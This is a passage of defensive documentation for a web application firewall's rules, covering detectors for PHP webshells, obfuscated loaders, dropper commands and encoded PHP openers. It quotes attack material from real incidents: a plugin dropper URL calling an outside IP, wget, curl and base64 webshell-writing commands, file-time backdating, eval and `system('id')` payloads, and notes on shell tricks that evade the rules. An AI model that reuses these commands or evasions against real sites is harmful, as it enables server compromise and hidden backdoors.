| Body-content scanner (code shapes, PHP openers, SQL keywords) | Which admin tooling writes this shape? Does the rule belong off `/wp-admin/`? | PHP_OPENER (#5) |
| Per-byte walker on body | Does it assume text? Multipart uploads carry arbitrary binary. | BAD_UTF8 (#3) |
| Rule that depends on buffer composition (e.g. `args + "&" + body`) | Tests pass complete, self-contained inputs, not rely on how the WAF concatenates args and body | BAD_UTF8 (#3) |

### Pre-merge checklist for a new detector

1. **Run on a captured production log.** Replay the rule against
   `cfm.waf.log` (or `access.log` if pre-WAF). Expect zero FPs at logonly
   over more than 24 h before promoting.
2. **Check `/wp-admin/` and `/wp-json/` traffic specifically.** Almost every
   FP above came through WP admin / REST. Carve out at the call site
   (cleanest) or with a per-vhost exclusion (operator-driven) rather than
   tightening the detector.
3. **Check bare-IP `host` traffic separately.** `WAF_IP_HOST` already catches
   it; another rule firing on the same requests double-challenges research
   scanners (Palo Alto Cortex Xpanse, Censys) at IP-only endpoints.
4. **Check Facebook + Instagram traffic.** AS32934 has its own crawler shapes
   (`facebookexternalhit`, in-app browser UAs), with URLs sometimes mangled by
   its link-preview infrastructure.
5. **For length / encoding / protocol-scheme rules, write the anti-pattern
   test first.** Take the most realistic legitimate input that could trip the
   rule (a multipart POST, a `data:` URI in the path, a `;base64,` body, a
   legacy ISO-8859-x form post) and assert it does not fire. Then the
   positive case.
6. **Start at `logonly`.** Promote only after `cfm webtop waf hit-rates`
   shows `ok_to_promote` (rate < 0.01%) over a representative window and the
   JSON log shows no host with a disproportionate hit count.

---

## Rule IDs

What each rule has hit, its false positives and what to do with it next
(promote, fix, delete): `docs/waf-rules-ledger.md`.

Every WAF rule has a stable numeric ID grouped by first digit:

| Group | Range | Family |
|---|---|---|
| 1xx | 100-199 | Path / traversal |
| 2xx | 200-299 | Client identity (UA) |
| 3xx | 300-399 | Injection (SQLi, XSS, RCE, b64, deserialization, XXE, shellshock, …) |
| 4xx | 400-499 | Upload / malware / obfuscation |
| 5xx | 500-599 | Auth abuse / brute force |
| 6xx | 600-699 | Header / protocol anomaly |
| 7xx | 700-799 | SSRF / external interaction |
| 8xx | 800-899 | Information disclosure / debug |
| 9xx | 900-999 | Reserved (future detectors) |

Stability rule: **never renumber** an existing ID. New rules get the next free slot in their semantic group. Drift between the Lua source of truth (`configs/lua/cfm_waf.lua`) and the Go mirror (`internal/webdetector/waf_rule_ids.go`) is caught by `TestWAFRuleIDs_LuaParity`.

The assignments themselves are not copied here (a copy drifted: it showed
block rules as logonly and missed 439, 440 and the CVE band). List them with
`cfm webtop waf rules` (`--json` for scripts) or `GET /api/v1/waf/rules`.

### Where IDs surface

- **WAF log line** — `cfm.waf.log` events carry `waf_rule_id=N` alongside the existing `reason=` field.
- **History persistence** — stored in `HistoryEvent.Payload["waf_rule_id"]` for forensic queries.
- **Behind-the-headline rules (`also_rule_ids`, 2026-10-06)** — `cfm.waf.log` and the history payload also carry `also_rule_ids`: the OTHER rules that matched the same request behind the headline (`cfm_waf.also_rule_ids`, distinct, ascending, at most 16; record-only, nothing enforces on them). Without it a logonly rule placed after a stronger one never appears anywhere: a 30-day fleet read (2026-10-06) found **zero** hits for 421-425 and 430-436/439, which run after 402 (block) and 404/437/438 (challenge). `GET /api/v1/waf/engine/summary?rule=<numeric id>&also=1` also matches events where the id is in `also_rule_ids` and reports how many as `also_matches` (without `also=1` a numeric filter stays headline-only, which the cfm-admin WAF page relies on); the MCP `waf_rule_detail` shows the split as `web_by_id {total_events, headline, also_matches}`. **Sampled, not exact:** the list rides the ip_push, and the edge sends at most one push per (IP, reason family, tier — and rule, on the block tier) per `push_cooldown` (60 s), so a rule matching behind the headline on 100 requests from one IP in a minute counts once. Read `also_matches` as a presence signal (does the rule fire at all, on which hosts/IPs), not a rate; an exact per-rule edge counter (a shdict `cfm_shdict.incr` per matched id, exposed via the bridge) is the follow-up if a promotion decision ever needs volumes. Residual: a rule after a **block** that short-circuits (`goto done`) is still never evaluated on that request, so it cannot appear in `also_rule_ids` either (cost design, see the autoblock decision record). The panel edge does not push, so it is web-only.
- **API** — `GET /api/v1/waf/rules` returns the registry with group / group_name / reason_family / default_mode.
- **Header lines** — the WAF reads up to `max_header_lines` (default 1000, never below 100) request header lines (`cfm_waf_util.waf_request_headers`); nginx forwards every line, so before 2026-10-09 a header past line 100 was invisible to the WAF. A request with more lines is logged as `[cfm] header_lines=over_max` (one line per IP a minute) and, under `max_header_lines_mode = "block"` (default `logonly` for burn-in), refused with `431` on the web edge / blocked as `WAF_HEADER_LINES` on the panel ports.
- **CLI** — `cfm webtop waf rules` prints the table grouped by family. `--json` for scripts.
- **Public Lua API** — `_M.get_rule_ids()` returns a copy of the `RULE_IDS` table; `_M.rule_id_for("rule_traversal")` looks up a single ID.

The `rule_id` field returned by the bridge's `/nginx/decision` endpoint is a **separate** namespace (decision-engine traffic-rule IDs, not WAF rule IDs). The WAF path uses `waf_rule_id` everywhere to avoid collision.

---

### Rules removed

A rule that logs for months and never earns a promotion is removed, not kept.
Its id stays reserved and is never given to another rule: old history rows and
excludes still hold it. A line that a node's `cfm_waf_config.lua` still has for
it is ignored.

| Removed | Rules | Why, and what still covers it |
|---|---|---|
| 2026-12-29 | 10035 (WP Rocket: a beacon the edge could not read whole), `logonly` | Every hit was a visitor's own browser. 10034 still refuses the exploit and a cut body that no browser sends |
| 2026-12-27 | 421 to 425 (`WAF_DROPPER`: a PHP dropper's exit markers, wget-then-curl, size probe, forged file time) and 430 (`.htaccess` / `.user.ini` handler lines), 432 (PHP in a body that starts as an image, a PDF or a ZIP), 433 (`eval` of a base64 literal), 435 (a function name joined from pieces), all `logonly` | Next to no hits on the 8 nodes. PHP in an uploaded file or as the body itself is blocked by 401, 402, 404, 415 and 416. Not seen any more: some of these shapes inside a JSON body |
| 2026-12-27 | 503 (`WAF_ADMIN_XSCREEN`: a request to a WordPress admin endpoint that did not come from its own screen), `logonly` | Nearly all its hits were real administrators; one did point at a break-in. An odd WordPress login is `account_takeover`'s to report now (`docs/account-takeover.md`). Nothing else sees a stored XSS that drives an administrator's own browser: a new administrator or plugin is the sign |
| 2026-12-27 | 610 (`WAF_RANGE_ABUSE`), `logonly`, and 611 (`WAF_BAD_UTF8`), `disabled` | 610 had no hit in the logs we keep, 611 only legitimate traffic (FP case 3) |

---

## Backdoor / obfuscation family (431-440)

Reason family **`WAF_BACKDOOR`**, in `_M.WAF_HIGH_RISK_REASONS`: a challenge
for a cleared client converts to block. The first set came from a captured
webshell (2026-05-19, `wp-content/themes/bridge/includes/radio.php`, a
char-pool-obfuscated PDF-polyglot loader). Each rule catches a different class
of evasion. Modes: 431, 434 and 436 `challenge_v2` (ban
held), 437 `challenge_v2`, 438 `block` (armed, 6 h ban), 440 `block` with its
ban held. Per-vhost exclusions apply as usual
(`cfm webtop waf exclude add /path --rule 431`).

### Rule 415 — `rule_upload_content_deep`

Family `WAF_UPLOAD_CONTENT`, **`block`** since 2026-11-24, its ban held per
rule (`HoldAutoblock`, `RULE_415 = 0`). 402's PHP / JSP openers (`<?php`, `<?=`
with a PHP expression after it, `<jsp:`) in uploaded **file** parts (a
`filename=`) past 402's 2 KB window: a webshell after 2 KB of image data, or
in a second file. Each part is read from its start, to the multipart budget
(16 KB). It also reads the `<?` short tag when code follows, which 402 does
not: 402 scans text fields too, and a ticket quoting `<? echo $title; ?>` is
no webshell. The tag names the file's extension (`UPLOAD_PHP_TAG_DEEP:<ext>`).

**Roundcube's attachment upload (2026-12-19).** In compressed data the short
tag with code-like bytes after it turns up by chance: a PDF attached in
Roundcube (qualityweb, 2026-12-18) was blocked three times. On Roundcube's
attachment upload only, a
file whose own first bytes say a binary format (PDF, JPEG, PNG, GIF, RIFF /
WebP, TIFF, ICO, ISO media, Office, RTF, MP3, FLAC, Ogg, Matroska) does not
count when its only match is the short tag; `<?php` always counts, and a text
file keeps the rule. Roundcube's upload is read where it can only be
Roundcube: a `cpanel.` / `whm.` / `webmail.` proxy host (as rule 302's cPanel
carve-out: on any other vhost a POST to `/cpsess1/…` boots that site's front
controller, whose plugins read `$_POST`), the **raw** path
`/cpsess<N>/3rdparty/roundcube/…` exactly, with no `%`, `//` or dot segment
(nginx's `$uri` decodes and merges them), and `_action=upload` as a whole
query parameter. There it is behind a cPanel session and attachments are
stored outside every docroot. Residual, as for 302: with
`proxysubdomainsoverride=1` a tenant's own `webmail.<domain>` site can be an
app.

**WordPress's media upload (2026-12-21).** The same waiver holds on
`/wp-admin/async-upload.php` (at the root or under one directory, the raw
path exactly, as for Roundcube) for a file under a media extension (images,
PDF, audio / video, legacy Office) whose own bytes say a binary format, sent
in the shape WordPress's uploader sends it: a `wordpress_logged_in_*` cookie,
a `_wpnonce` field and the file in the `async-upload` field. An admin on
beprincess.gr (mars) was refused a WebP product photo four times in five
minutes on 2026-12-16. WordPress refuses that endpoint without a login that
may upload files and keeps a file only under an allowed extension. Residual
(review 2026-12-21): the edge cannot tell that the vhost runs WordPress. On a
site whose front controller takes every path and stores uploads without a
login, a sender who forges that shape and knows the test below gets a
short-tag file past 415; `<?php` still blocks. The shape keeps the waiver off
every request not aimed at it.

**On both, the short tag must not look like a statement.** A `<?` in the file
opens one when, before the first non-text byte, the printable text after it
holds a `;` (or ends with `?>`) and a `(`, a backtick, `include` or
`require` (`bf415_shell_like`). Chance bytes do not: 4 GB of random bytes
behind a WebP header tripped the short-tag read in 40 parts (about one per
100 MB of uploads), and none had such a statement; the longest printable run
after the opener was 10 bytes. Every short-tag shell of the reviews below
does, so it still blocks on both endpoints, as does `<?php`, a text file or a
non-media name. A sender who knows the test can defeat it (a high byte in a
string before the call); that is why it waives only where the endpoint
itself needs a login, never elsewhere. More than 64 openers in a part count
(fail closed).

Everywhere else 415 is unchanged. Two wider waivers were
reviewed and dropped: one read from cfm-edge's body facts (their short-tag
check is narrower, `<?$a=$_COOKIE;…` glued, and a decoy file could vouch for
the shell through an extension the two sides compute differently), and one
keyed on the bytes holding no superglobal or shell call (a `<?=` shell built
from `getenv()` / `getallheaders()` avoids any such list, and the sender picks
the magic bytes). Another site with the same false hit on another endpoint gets a
rule-scoped exclude (`--type path --rule 415 --scope <host>`).

402 reads superglobal words only in file parts and only next to a PHP opener
in the same part (any `<?` but an XML-style PI PHP cannot parse:
`<?xml version=`, `<?xml-stylesheet`, `<?xpacket`, `<?mso-application` plus an
attribute; `<?xml:` is a goto label and counts; or `<script
language="php">`). So `$_POST` in a ticket or an attached `error.log` is no
402 FP; `<?php` / `<?=` alone still block anywhere in the window.

**Promotion (2026-11-24).** Logonly from 2026-10-09: these bytes were never
scanned before, and a text attachment quoting PHP would be a 6 h ban at block.
Two fleet reads before the promotion:
- 14 days to 2026-11-17: 2 hits, both media-library uploads by Greek admins,
  which the log could not name (hence the extension tag);
- the 7 days after: 1 hit, a `.png` carrying `<?php` POSTed to Bricksforge's
  `/wp-json/bricksforge/v1/form_file_upload` on novamotors.sa (orion), from
  Venezuela. Nothing landed (no new file under uploads, no Imunify hit).

At `block` the edge answers 403. The ban is held: `WAF_UPLOAD_CONTENT` is
armed by 402, and a ban for a real file that quotes PHP would be 6 h;
`RULE_415 = 1` arms it. Held, it runs late with the other held rules
(after every armed block rule), so a request 402 or an armed rule also catches
keeps that rule's headline and ban. Exempt on the same legit-archive
endpoints as 402. Why straight to block, and the panel ports: "Rule 417".
cfm-edge's native engine answers it first: "Rule 415",
under rule 416.

### Rules 431, 434 and 436 — PHP obfuscation shapes

`challenge_v2` since 2026-12-27 (`logonly` before), all scans of a POST body's
first 2 KB, but on the known archive-upload endpoints. They are there for PHP
inside a JSON or a text body, which the upload and webshell rules do not read
that way. No hit on the 8 nodes before the promotion.

**A cleared client's hit is a 403 and never a ban.** The family is high-risk, so
the edge turns such a hit into a block, and the family is armed: `HoldAutoblock`
(`RULE_431`, `RULE_434`, `RULE_436` = 0) keeps the ban away from a logged-in user
who pasted code. Set one to 1 to ban.

| Rule | Matches | Tag | Why no legit code matches |
|---|---|---|---|
| 431 `rule_php_char_pool_obfuscation` | 3+ dot-concatenated indexed reads of the **same** variable (`$p[61].$p[7].$p[34]`, building `gzinflate`): FOPO / PHP-Obfuscator / Code-Eater output, where the function name never appears as a substring | `CHAR_POOL_BUILDER` | legit PHP reads arrays in a loop or with `implode` |
| 434 `rule_php_superglobal_callable` | a superglobal invoked as the callable: `$_GET[…](`, `$_POST[…](`, `$_REQUEST[…](`, `$_COOKIE[…](`, `$_SERVER[…HTTP_…](` (the dominant post-2020 backdoor; no function is named) | `SG_<GET\|POST\|REQUEST\|COOKIE\|SERVER_HTTP>_CALL` | legit code uses superglobals as values or keys, never followed by `(` |
| 436 `rule_php_decode_chain` | 3 decoder calls (`base64_decode`, `gzinflate`, `gzuncompress`, `gzdecode`, `str_rot13`, `strrev`, `hex2bin`, `convert_uudecode`, `bzdecompress`, each followed by `(`) within 300 bytes | `DECODE_CHAIN` | plugins and WP core (`wp-includes/pomo`) use them in separate functions, far apart |

431 covers hidden decoder names, 436 the literal, hand-rolled form. All three
are cfm-edge's native engine's to answer ("Rule 434" and
"Rules 431 and 436", under rule 416).

### Rules 437 / 438 — `rule_php_encoded_opener` (JS `\x` hex-escape) · `rule_php_encoded_opener_b64` (base64)

One detector, two ids by encoding (base64 checked first):

| Rule | Encoding | Bytes detected | Tag | Mode |
|---|---|---|---|---|
| **438** | base64 of `<?php` | `PD9waHA`, case-sensitive, at a base64 value boundary | `B64_PHP_OPENER` | `block` |
| **437** | JS `\x` hex escape | `\x3c\x3fphp` (lowercased body) | `JS_HEX_OPENER` | `challenge_v2` |

**Removed forms (audit F16).** URL (`%3C%3Fphp`), HTML-entity (`&lt;?php`) and
JS-unicode openers are how legit content travels: a urlencoded body encodes a
`<?php` typed into any field, rich-text editors escape pasted code, Go's
`encoding/json` escapes `<`. A marker-bearing payload in those encodings is
still caught by 404, which url-decodes the body. base64 `<?=` (`PD89`) is not
matched: a 4-char token, 6/6 FP in review.

**Why these two remain.** A browser never base64-encodes a form field, and the
boundary anchor drops mid-blob collisions (a product feed with base64-encoded
code samples, the class of rule 326's `rO0AB`); a real smuggled opener starts
its value (`?p=PD9waHA…`). A review found 16/16 base64 openers were botnet
POSTs to `/xmlrpc.php`. 437 is the only coverage for a markerless hex opener:
a form body cannot carry a literal `\x3c` (a backslash encodes as `%5C`), and
`normalize()` does not unwrap `\xNN`, so 404 never sees it.

**Scope.** Both are suppressed on `/wp-admin/*` (WPCode / Code Snippets post
base64 `<?php` there), except that 438 stays `logonly` on the pre-auth
`admin-ajax.php` / `admin-post.php` (audit F11, FP case 5). 438 went to
`block` on 2026-11-17 (14 hits in 7 days, all exploits: Bricks
`render_element`, WP Project Manager `pm/v2`).

**Source: cfm-edge's native engine (stage 3 since 2026-12-28), the Lua behind it.**
"Rules 437 and 438", under rule 416.

The captured radio.php (PDF magic + char-pool + eval loader) trips 431.

---

## Rule 440 — `rule_plugin_dropper_cmd` (a fake plugin's command call)

Family **`WAF_BACKDOOR`**, tags `PLUGIN_CMD:DOWNLOAD` / `PLUGIN_CMD:RUN`,
**`block`** at the edge. Its `waf_security` ban and alert are **held in code**
(`HoldAutoblock`, `RULE_440 = 0`): `task=run` alone is the marker, and a page
can make a visitor's browser send it (an `<img>` src), which would plant a 6 h
node-wide ban on the visitor. `RULE_440 = 1` arms it. As a held block rule it
runs late in `cfm_waf.lua`, so it never shadows an armed rule's ban.

**Why.** The last step of a WordPress takeover (vol2.gr, titan; the same
operator in October): stolen login, a random-named plugin uploaded through
`update.php?action=upload-plugin`, then
`GET /wp-content/plugins/wp-m9xxwfjz24/wp-m9xxwfjz24.php?task=download&url=http://151.245.195.51/bog`
and `…?task=run`.

**Matches** a `.php` file (or PATH_INFO after one) under
`/wp-content/plugins/` or `/wp-content/mu-plugins/`, any depth and install
directory, whose `task` is `download` with a `url` field holding a URL, or
`run`. Fields read as PHP registers them (`php_request_fields`: query, and a
form body on a POST), every value, case and blanks ignored.

**FP evidence:** the October and November domlogs of seven nodes: no request
to a PHP file under those directories carried `task` outside these attacks.

**Not covered.** A theme's PHP file; another content directory (Bedrock's
`/app/plugins/`, a renamed `wp-content`); a directory index
(`/wp-content/plugins/x/?task=run`); another field name; a `url` without a
scheme (`151.245.195.51/bog`, `//host/x`) or no `url` (the URL inside the
dropper); a command in a header or cookie; a form body padded past
`waf_body_max_len` (32 KB): only the query is certain. The upload
itself is not refused: a logged-in upload is the administrator's own action,
as far as the edge can tell.

## Rule 331 — `rule_shell_write_exec` (a webshell terminal writing a dropper)

Family **`WAF_RCE`**, `block` with the ban held (`RULE_331 = 0`), reasons `WAF_RCE:SHELL_FETCH_TO_EXEC`,
`WAF_RCE:SHELL_REDIRECT_TO_EXEC`, `WAF_RCE:SHELL_TOUCH_BACKDATE`.

**Why.** The tophair.gr backdoor (2026-10-08), a WPCode snippet serving a
terminal at `/?dark&term=1`, took commands as a POST form field:
`wget -q https://…/m.jpg -O wp-admin/css/colors/midnight/colors.php`,
`curl -o … .php`, `echo <base64> | base64 -d > upgrade.php`,
`touch -d '2025-07-10 20:39' g.php`. Rules 310-317 read the query only.

**Matches**, on the decoded, lowercased args and body (`get_norm_ab`), a
command at a command position (a value start, after `;` `|` `&` a backtick
`$(` or a newline, inside a JSON value or `sh -c '…'`), the verb optionally
behind a `…bin/` path or up to three prefix words (`sudo`, `nohup`, `env`,
`exec`, `command`, `busybox`, `nice`, `time`, `xargs`, an assignment such as
`HOME=/tmp wget`). It reads the surface as the shell would, quote-aware, with
JSON's escapes. The command must:

| Tag | Command |
|---|---|
| `FETCH_TO_EXEC` | `wget` / `curl` writing to an executable name: `-O` / `-o` (alone or ending a cluster), `--output`, `--output-document`, or the URL's own file name (`curl -O`, `wget` with no output option, not `--spider` / `--delete-after`). `-O -` is stdout (the `wget -q -O - …/wp-cron.php` cron line). |
| `REDIRECT_TO_EXEC` | `echo` / `printf` / `cat` / `base64` / `xxd` / `wget` / `curl` / `perl` / `python[3]` / `php` / `openssl` / `gzip` / `gunzip` with `>`, `>>`, `>\|`, `&>`, `&>>` to an executable name, or `tee [-a]` of one after a pipe. |
| `TOUCH_BACKDATE` | `touch` with `-d` / `-t` / `-r`, `--date` or `--reference` before its first operand. |

Executable names: rule 401's PHP set (`_cve_sfl_has_exec_ext`: `.php`,
`.php[0-9]*`, `.phtm[l]`, `.pht`, `.phar`) plus `.inc`, `.htaccess`,
`.user.ini`; only the last extension counts (`x.php.txt` is not).

**Why the ban is held.** Form values never carry these, but a tutorial in a
ticket or comment can, and so can staff saving a how-to post. There is
deliberately no logged-in / `/wp-admin/` exemption: colors.php lives under
`/wp-admin/`, and its planter holds an admin cookie. Over titan's access-log
query strings (2026-10-27: 1 263 vhosts, 2.03 M queries) it logged none.
Logonly 2026-10..12, every hit was an exploit from a datacenter or proxy IP,
mostly one per site: `{source}<?=`echo …`` template injection on
`/index.php?pXXXX=`, the WP Project Manager `/wp-json/pm/v2/…?id=0|system`
RCE, pearcmd `config-create` on admin-ajax.php (fleet 2026-12-06: 21 hits by
id in 7 days; on earth, 13 lines over two weeks, none from a Greek ISP). It
blocks since 2026-12-06 with the ban held per rule (`HoldAutoblock`;
`RULE_331 = 1` arms it), so a pasted how-to costs one 403, never a ban. Held,
it runs in the late group (after traversal, before 417), not beside 330 at
step 60c; the logonly dropper / backdoor scanners still run before it. Block
tier also applies on the panel ports, where only the query is read (0 panel
hits fleet-wide in the 7 days before).

**Cost.** Plain finds, judged by the byte before; linear in the body. A body
naming no executable file reads `touch` only. Bounds: per command 4 KB, 32
words, 256 special bytes; per verb 64 commands a request. Measured alone:
under 1 µs on ordinary requests, ~100-160 µs on 19 KB naming `.php` and a
verb on every line, ~0.1-1.5 ms on a 32 KB body built against it (`check()`
itself costs ~5-10 ms on 19-32 KB).

**Not covered.**
- A real command behind 64 decoys of the same verb.
- The surface is lowercased, so wget's `-o` (log file) reads as `-O`:
  `wget -o log.txt URL/x.php` hides the download under the URL's name.
- Shell tricks: `w''get`, `$x`, `${IFS}`, `./wget`, a name built at run time,
  `cp` / `mv` of a fetched file, a prefix outside the list.
- PHP's own writers (`file_put_contents`): rules 404, 434 and 436 judge PHP.

Tests: `scripts/tests/cfm_waf_shell_write_exec_test.lua`.

## Rule 338 — `rule_b64_nested` (a payload under a second base64 layer)

Family **`WAF_B64_INJECT`**, `logonly` (burn-in since 2026-12-27), reasons
`WAF_B64_INJECT:NESTED_PHP_OPENER` and `WAF_B64_INJECT:NESTED_SHELL_<331's tag>`.

**Why.** The YOOtheme attack on virgo (CVE-2026-154967, 2026-12-26) posted a
base64 JSON whose command carried base64 PHP. 304 decodes one layer and looks
for literal code in it; 331, 404 and 438 decode none. 35 of 35 real payloads
passed every rule; with one layer less, 331 or 438 blocks the same payload.

**What it reads.** Each value that is wholly base64 (or base64url), 40 bytes or
more: a form field or query parameter as PHP reads it, or a whole string of a
JSON body. In the decoded text it looks for 438's `PD9waHA` at a value boundary and
runs 331's command reader. Line breaks in the value are dropped. A `data:` URI
is not wholly base64 and is skipped.

**Before a promotion** read its hits on `/wp-admin/` and page builders (a
snippet plugin that encodes twice would match). A block would be
`WAF_B64_INJECT`'s first and arm the family's autoblock: decide the ban
(`HoldAutoblock`) in the same change.

**Not covered.** A third layer; another encoding between the two; a payload cut
before its marker; other stray bytes in the outer value (`.`, `!`), which PHP's
`base64_decode` skips.

## Rule 339 — `rule_cmd_payload_shell_redirect` (`2>&1` in the query)

Family **`WAF_CMD_PAYLOAD`**, `logonly` (burn-in since 2026-12-27), reasons
`WAF_CMD_PAYLOAD:PAY_REDIR_STDOUT` (`2>&1`) and `:PAY_REDIR_NULL`
(`2>/dev/null`). The query only: a comment may quote a command.

**Why.** The same attack drove its shells by GET (`?c=…`, `?q=…`). Of 299
distinct commands that reached a site none matched a rule (312 to 317 know
`;wget`, `;curl`, `;bash`, `;sh` and the pipes); 118 carry one of these two. A
day of virgo's access log (1.74 M lines) held 15, all the attacker's. The rest
(`?c=id`) have no marker a query rule could use.

Tests for both: `scripts/tests/cfm_waf_nested_shell_test.lua`. Both are
cfm-edge's native engine's to answer (engine 13, stage 3 since 2026-12-28), the Lua behind it.

## Rules 332 and 416 — PHP code in the query, a PHP file as the body

**Why.** The dmkomotinis.gr Joomla compromise (earth, 2026-11-12). Fabrik
3.10's listfilter evaluates `<element>[value]` when `<element>[eval]=1`; the
attacker wrote `up.php` with
`…[value]=$h=fopen('up.php','w');fwrite($h,chr(60).chr(63)…)`, a dropper
writing `php://input` to `$_GET['f']`, then POSTed the 58 KB yavuzshell.php
to it as `application/octet-stream`. Every request reached the origin; the WAF
logged nothing. The Fabrik `[eval]` index itself is rule 10029 (`WAF_CVE`,
CVE-2026-67282, `block`, armed; `WAF_CVE.md`).

**Modes.** Both `block` since 2026-11-17, after a 7-day burn-in on the 8 edge
nodes:
- 332: 44 hits from 34 IPs, every one an exploit (ThinkPHP / ThinkCMF
  `file_put_contents`, pboot `{pboot:if(…)}`, Drupal `#post_render`, a CGI
  `TEMPLATE=…<?php system('id')`, Magento `/paypal/transparent/response/?<?=eval(…)`).
  `WAF_RCE` is armed: a 332 hit bans for the `[waf_security]` `BLOCK` TTL
  (6 h by default).
- 416: 289 hits from 269 IPs, every one an exploit (the PHPUnit
  `eval-stdin.php` sweep, a PUT dropper). Its ban was held per rule
  through a second burn-in and is armed since 2026-11-24 (74 hits from 66
  IPs in 5.5 days, all datacenter, 0 GR/CY): a 416 hit bans for the
  `[waf_security]` `BLOCK` TTL (6 h by default). Its multipart leg
  (`_MULTIPART`) blocks and bans the same way since 2026-12-22.
  `RULE_416 = 0` holds it again. Armed, it runs at step 60e again, before
  the held rules.

### Rule 332 — `rule_php_code_args`

Family **`WAF_RCE`**, reasons `WAF_RCE:PHP_ARGS_<TAG>`. **Matches**, per query
parameter (split on raw `&` as PHP does, `+` as space, url-decoded twice,
lowercased), a call to a file writer or code runner (`file_put_contents`,
`fopen`, `fwrite`, `fputs`, `file_get_contents`, `move_uploaded_file`,
`shell_exec`, `passthru`, `system`, `exec`, `proc_open`, `popen`,
`pcntl_exec`, `assert`, `eval`, `create_function`, `call_user_func[_array]`,
`include[_once]`, `require[_once]`, `curl_exec`; not a method, a static
method, a variable or part of a longer name) **together with** something only
PHP source carries, in the same parameter. The tag names it: `OPEN` (`<?php`,
`<?=`), `SUPERGLOBAL`, `DECODE` (`base64_decode(`, `hex2bin(`, `gzinflate(`,
…), `RETURN`, `ASSIGN` (`$x =`), `DYNAMIC_CALL` (`$x(`), `CONCAT` (`'…'.'…'`),
`CHR_CHAIN` (3+ `chr(`), `NAME_STRING` (a sink named in a string built from
pieces, then called through `$x(` or `)(`).

**Why both halves.** Each alone occurs in real traffic: a static page linking
`style.css?v=<?php echo rand(…); ?>` (Googlebot fetches it weekly), a search
for `operating system (linux)`, Oracle / Postgres SQLi with `CHR()`.

**FP evidence:** 7 days of edge `access.log` on all 8 edge nodes: ~150
matches from more than 10 exploit families (Fabrik, ThinkPHP, SPIP, Magento,
ThinkCMF, Drupal, pearcmd), no legitimate one. Replayed over dmkomotinis.gr's
raw log (1 386 queries) it matched every request of the chain that wrote a
file (39), not the probes (`1;`, `sleep(3);`). Expected noise: a search for
PHP code on a developer site. cPanel json-api / execute saves never reach it:
they pass the panel gate before the WAF (`cfm_panel_hosts.is_panel_api_or_sso`).

**Not covered.** The query only. Fabrik (like most of these apps) reads
`$_REQUEST`, so the same payload in a urlencoded body is not read by 332, and
404 needs a `<?`, `$_`, `eval`, `system` or `exec` marker that
`$h=fopen(…);fwrite($h,chr(…))` lacks. Reading form bodies needs editor
exclusions first: planned as a separate logonly rule (form fields, JSON string
values, cookies). **Order:** runs late, beside 330, so a payload that also
trips an armed block rule keeps that rule's headline.

Tests: `scripts/tests/cfm_waf_php_code_args_test.lua` (416); 332's are cfm-edge's
(`modules/cfm_waf/tests/query.rs`).

### Rule 416 — `rule_php_file_body`

Family **`WAF_PHP_WEBSHELL_BODY`**, reasons
`WAF_PHP_WEBSHELL_BODY:BODY_IS_<KIND>_<CT>`. **Matches** a POST / PUT / PATCH
body that opens with `<?php` / `<?=` (after an optional BOM and blanks;
KIND `PHP_FILE`), or a `GIF87a` / `GIF89a` header with a PHP tag in the first
256 bytes (`GIF_POLYGLOT`). CT names the Content-Type class (`NONE`, `OCTET`,
`TEXT`, `FORM`, `JSON`, `XML`, `MULTIPART`, `OTHER`).

**A multipart label no longer excludes the body (2026-12-21).** It did, as
402's, but PHP reads the Content-Type differently: whenever PHP does not
parse the body as multipart itself, the raw body is in `php://input`.
Measured through the edge, Apache and PHP-FPM on virgo, each of these left a
PHP file there while the old exclusion skipped it:
- `multipart/mixed`, `multipart/related` (any `multipart/*` but `form-data`):
  nothing else matched either, a real bypass;
- an empty `Content-Type:` line before `multipart/form-data` (Apache merges
  them, PHP sees `, multipart/…`), and `multipart/form-data` without a
  `boundary`: 402 blocked these already (`UPLOAD_PHP_TAG`, it reads the
  first non-empty label), but only inside the first 2 KB of the
  body (`max_scan_len`).

A real multipart body opens with its boundary, never with a PHP tag, so the
check now runs on every body. Such a hit is tagged `_MULTIPART`
(`BODY_IS_PHP_FILE_MULTIPART`) and runs at `CFG.php_file_body_multipart_mode`:
`block` since 2026-12-22, never above the rule's own mode (`logonly` in
`/etc/cfm/cfm_waf_config.lua` takes the leg alone back, `disabled` turns it
off). Its burn-in, 2026-12-22 01:13 to 21:00 on the 8 edge nodes: no hit on
customer traffic (1.09 M bodies of every Content-Type went through 416; how
many were multipart is not counted), and a test request showed the leg
matching and logging. Besides `mixed` / `related` it is what blocks a PHP file
sent by PUT / PATCH as `multipart/form-data` (402 reads POST only), or where
402 stands down or is excluded. `RULE_416 = 0` holds the ban of the whole
rule; the leg has no ban switch of its own. Zero hits also means no attack was seen: it is promoted
for the raw PHP file it stops, and because no real multipart body can open with a
PHP tag. MULTIPART is the media type itself (`multipart/*`, as PHP cuts
it at `;`, `,` or a blank), never a parameter: `application/octet-stream;
x=multipart/` stays OCTET and blocks. The native engine's
rule (`configs/cfm-waf.rules`, rev 2) dropped its multipart gate in the same
change, so the shadow comparison stays like for like.

**Why shaped this way.** It tests the body's first bytes, not its label, so
relabelling the upload as a form does not help: a real form body opens with a
field name, JSON with `{` / `[`, XML with `<?xml` or an element. A form FIELD
holding PHP (`content=<?php …`) starts with its name and is not matched. A raw
body that IS a PHP file has no ordinary sender. 404 does not read
`application/octet-stream` and scores only 2 KB (yavuzshell.php's first
`eval` is at byte 4 077).

**Scope.** Bodies are read where cfm.lua reads them (a POST to any `*.php`; a
PUT / PATCH under the size and type gate). Skipped: a PUT / PATCH under
`/remote.php/` (Nextcloud / ownCloud sync uploads `.php` files raw), and a PUT
/ PATCH on a cPanel Web Disk host (`webdisk.<domain>`), only under Step 0d's
gates (`proxysubdomains=1`, `proxysubdomainsoverride=0`, a registrable
domain), since the Host is the client's.

**FP evidence:** the access log holds no Content-Type or body; the dropper's
footprint (a POST over 2 KB to a `*.php` with a `.php` name in its query)
matched only dmkomotinis.gr in 7 days. The burn-in above was the measurement.

**Source: cfm-edge's native engine decides (stage 3, every rule of
`configs/cfm-waf.rules` since 2026-12-28); the Lua stands behind it.** The engine
(`cfm edge waf`, on by default since 2026-12-29; cfm-edge `NATIVE-WAF.md`) answers from `configs/cfm-waf.rules`
(its `php_file_start` check, the KIND only; the CT class stays the Lua's),
and `cfm_waf.lua` compares: a disagreement is one `[cfm_waf]
kind=waf_parity rule=416 lua=<tag|-> native=<tag|->` line in the edge's
error log (at most 30 a minute per rule per worker, with its `request_id`), and every
comparison is counted: one `[cfm_waf] kind=waf_parity_summary v=1 rule=416
window=300 … compared= agree= differ= no_line= not_done= not_loaded= no_ffi=
